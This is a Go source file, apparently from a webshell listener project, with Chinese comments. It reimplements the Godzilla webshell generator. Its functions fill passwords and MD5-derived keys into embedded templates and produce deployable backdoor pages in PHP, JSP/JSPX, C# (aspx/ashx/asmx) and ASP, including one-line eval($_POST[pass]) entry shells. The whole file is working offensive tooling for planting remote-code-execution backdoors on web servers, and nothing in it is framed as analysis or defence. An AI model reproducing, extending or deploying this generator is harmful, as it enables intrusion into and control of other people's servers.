// Package gen 生成可投放的马文件（复刻 Godzilla 的 generate 逻辑）。
package gen

import (
	"crypto/md5"
	"encoding/hex"
	"strings"

	"xuantong/webshelllistener/engines/godzilla/assets"
)

func key16(secretKey string) string {
	sum := md5.Sum([]byte(secretKey))
	return hex.EncodeToString(sum[:])[:16]
}

// PHPKey 返回该 secretKey 对应的 16 位派生密钥，方便排查。
func PHPKey(secretKey string) string { return key16(secretKey) }

// PHPShell 生成 PHP_XOR_BASE64 马：模板里 {pass} / {secretKey} 替换为
// 密码与 md5(secretKey) 前 16 位（注意不是原始 secretKey）。
func PHPShell(pass, secretKey string) []byte {
	s := string(assets.PHPShellTemplate())
	s = strings.ReplaceAll(s, "{pass}", pass)
	s = strings.ReplaceAll(s, "{secretKey}", key16(secretKey))
	return []byte(s)
}

// PHPShellRaw 生成 PHP_XOR_RAW 马（raw.bin，读 php://input，请求体为裸 XOR 字节）。
func PHPShellRaw(pass, secretKey string) []byte {
	s := string(assets.PHPShellRawTemplate())
	s = strings.ReplaceAll(s, "{pass}", pass)
	s = strings.ReplaceAll(s, "{secretKey}", key16(secretKey))
	return []byte(s)
}

// PHPShellEval 生成 PHP_EVAL_XOR_BASE64 的入口马：只有 eval($_POST[pass]) 一行，
// 真正的 shell 由客户端每次随请求带过去（见 codec.PHPEvalXor 的 evalBody）。
func PHPShellEval(pass string) []byte {
	return []byte(strings.ReplaceAll(string(assets.PHPShellEvalTemplate()), "{pass}", pass))
}

// JSPShell 生成 JAVA_AES_BASE64 马（.jsp 或 .jspx）。
//
// 复刻 JavaAes/Generate.java：{globalCode} = base64GlobalCode.bin、{code} = base64Code.bin，
// 两者都先替换 {pass}/{secretKey}；.jspx 还要把 < > 转义成 &lt; &gt;。
func JSPShell(pass, secretKey string, jspx bool) []byte {
	return jspShell(pass, secretKey, jspx, false)
}

// JSPShellRaw 生成 JAVA_AES_RAW 马：与 base64 版同一套 .jsp 外壳，只换 raw 的两个模板。
func JSPShellRaw(pass, secretKey string, jspx bool) []byte {
	return jspShell(pass, secretKey, jspx, true)
}

func jspShell(pass, secretKey string, jspx, raw bool) []byte {
	global := string(assets.JSPGlobalCode())
	codeTmpl := assets.JSPRequestCode()
	if raw {
		global = string(assets.JSPRawGlobalCode())
		codeTmpl = assets.JSPRawRequestCode()
	}
	global = strings.ReplaceAll(global, "{pass}", pass)
	global = strings.ReplaceAll(global, "{secretKey}", key16(secretKey))

	code := string(codeTmpl)

	tpl := string(assets.JSPShellTemplate())
	if jspx {
		tpl = string(assets.JSPXShellTemplate())
		global = strings.ReplaceAll(strings.ReplaceAll(global, "<", "&lt;"), ">", "&gt;")
		code = strings.ReplaceAll(strings.ReplaceAll(code, "<", "&lt;"), ">", "&gt;")
	}
	tpl = strings.ReplaceAll(tpl, "{globalCode}", global)
	tpl = strings.ReplaceAll(tpl, "{code}", code)
	return []byte(tpl)
}

// CSharpShell 生成 C# 马（.aspx / .ashx / .asmx）。
//
// 复刻 cshapAes/Generate.java：loader 代码模板（base64.bin 或 raw.bin）替换
// {pass}/{secretKey} 后塞进外壳的 {code} 占位。
func CSharpShell(pass, secretKey, suffix string, raw bool) []byte {
	code := string(assets.CSharpCodeTemplate(raw))
	code = strings.ReplaceAll(code, "{pass}", pass)
	code = strings.ReplaceAll(code, "{secretKey}", key16(secretKey))

	if suffix == "asmx" {
		// ASMX 走 CSHAP_ASMX_AES_BASE64：WebMethod 名 = pass，代码内联，没有 {code} 占位
		ws := string(assets.CSharpASMXWebServiceTemplate())
		ws = strings.ReplaceAll(ws, "{pass}", pass)
		ws = strings.ReplaceAll(ws, "{secretKey}", key16(secretKey))
		return []byte(ws)
	}
	tpl := string(assets.CSharpShellTemplate(suffix))
	return []byte(strings.ReplaceAll(tpl, "{code}", code))
}

// ASPShell 生成 ASP 马。
//
// 复刻 aspXor/Generate.java：模板 = <className>.bin，替换 {pass} / {secretKey}
// / {findStrLeft} / {findStrRight}（后两个是 md5(pass+key) 的 6 位标记）。
func ASPShell(pass, secretKey, className string) []byte {
	key := key16(secretKey)
	sum := md5.Sum([]byte(pass + key))
	hexed := hex.EncodeToString(sum[:])

	s := string(assets.ASPShellTemplate(className))
	s = strings.ReplaceAll(s, "{pass}", pass)
	s = strings.ReplaceAll(s, "{secretKey}", key)
	s = strings.ReplaceAll(s, "{findStrLeft}", hexed[0:6])
	s = strings.ReplaceAll(s, "{findStrRight}", hexed[20:26])
	return []byte(s)
}

// ASPClassName 把加密器名映射到 ASP 模板类名。
func ASPClassName(codecName string) string {
	switch strings.ToUpper(codecName) {
	case "ASP_XOR_BASE64":
		return "AspXorBae64"
	case "ASP_RAW":
		return "AspRaw"
	case "ASP_XOR_RAW":
		return "AspXorRaw"
	case "ASP_EVAL_BASE64":
		return "AspEvalBase64"
	}
	return "AspBase64"
}

// CSharpEvalShell 生成 CSHAP_EVAL_AES_BASE64 的入口页（JScript，只有一行 eval）。
func CSharpEvalShell(pass string) []byte {
	return []byte(strings.ReplaceAll(string(assets.CSharpEvalShellTemplate()), "{pass}", pass))
}
